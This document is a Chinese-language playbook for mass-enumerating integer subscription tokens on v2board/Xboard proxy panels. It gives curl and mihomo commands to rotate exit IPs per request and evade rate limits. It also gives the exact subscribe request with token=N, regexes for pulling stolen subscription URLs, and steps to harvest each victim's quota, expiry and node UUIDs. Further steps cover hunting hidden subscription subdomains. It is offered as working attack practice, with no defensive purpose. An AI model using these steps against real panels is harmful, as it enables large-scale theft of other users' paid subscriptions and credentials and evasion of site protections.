# 整数 token 批量枚举：轮询出口 + 抽取 / 富化

对大批「注入已修」的 v2board/Xboard 面板做 `client/subscribe` 整数 token 枚举时，命中质量和下面几条直接相关。

## 为什么必须用轮询出口
单 IP 跨站扫 `token=N`，大量站会按 IP 限流，表现为「整片站 200/0 字节 或 403」= 假阴性。
实测同一批硬化面板：单 IP 直连只出 **20 站**有数据；改「每请求换 IP」的轮询出口后同一批暴涨到 **117 站**。
限流是批量枚举的头号质量杀手，别把「整片 0」当「站死了」。

## mihomo 轮询配置
1. 拉完整 clash 配置（含一个 `type: load-balance` 的组，常见名 `轮询`，不是只给节点列表）：
   `curl -s -A 'clash.meta' '<订阅URL>' -o sub.yaml`
2. 启动：`/root/.local/bin/mihomo -f sub.yaml -d <workdir>`（mixed-port 7890，external-controller 127.0.0.1:9090）
3. 全量走轮询组（load-balance = 每连接/请求换节点）：
   `curl -X PUT 127.0.0.1:9090/configs -d '{"mode":"global"}'`
   `curl -X PUT 127.0.0.1:9090/proxies/GLOBAL -d '{"name":"轮询"}'`
4. 验证：`curl -x http://127.0.0.1:7890 https://api.ipify.org` 连打数次，IP 应各不相同。
5. Python：`proxies={"http":"http://127.0.0.1:7890","https":"http://127.0.0.1:7890"}`；每请求自动换 IP，站内可小并发（10–25）。
   多机分担：每台各自起一个 mihomo 轮询出口，各扫一半站点，产物 scp 回来合并。

## 枚举请求
`POST <base>/api/v1/client/subscribe`  JSON `{"token":N,"_method":"GET"}`  UA `Surfboard/2.2.0`。
扫 `N=1..99`（既做检测也做首轮富化）。命中即从响应首行 `#!MANAGED-CONFIG <url>` 取订阅 URL。
- **token 抽取要覆盖两种形态**：`?token=<32hex>` **和** 路径 `/([0-9a-f]{24,40})`。很多站回显 `https://<域>/s/<hex>` 或 `/bs/<hex>`，只用 `token=([0-9a-f]{32})` 会把这些站全判 0（实测漏掉一大批）。
- `token=1/3` 返 200 + 0 字节 是「该十进制前缀的用户无套餐」，**不代表整站不可枚举**——同站 `token=32` 可能直出完整配置（「梦想云」就是这样被误判漏掉的）。检测固定扫一段 `1..99`，别只试 `1/2/3/19`。

## 富化（每条命中做一次，都是单请求，可直连）
- **配额/到期**：`GET <订阅URL>`（别用 HEAD —— HEAD 可能 405 且漏头）取响应头
  `Subscription-Userinfo: upload=..;download=..;total=..;expire=..`。body 被加密也能拿到这个头。
- **节点数**：**直连**（不经代理，单请求无限流）`GET <订阅URL>` 带 `UA: clash.meta`，数正文里的 `type:` 行（=proxy 条目数）；`UA: v2rayN` 往往更多；用 Surge UA 解析会得 0（是假象，不是没节点）。
- **uuid**：节点链接里 `vless://<uuid>@` / vmess `id`，或 config 正文 grep 36 位 uuid。

## 端点常不在面板主域
`<主域>/api/v1/client/subscribe` 可能直接 404，真正的整数枚举端点在一个独立订阅子域
（如主站 `gx.example.com`、端点在 `ezv.example.net`）。主域扫 0 命中时，从配置里的 MANAGED-CONFIG 域、
子域枚举（certspotter）、前端 JS 里找真实订阅域再来打，否则整个站会被漏判成「不可枚举」。
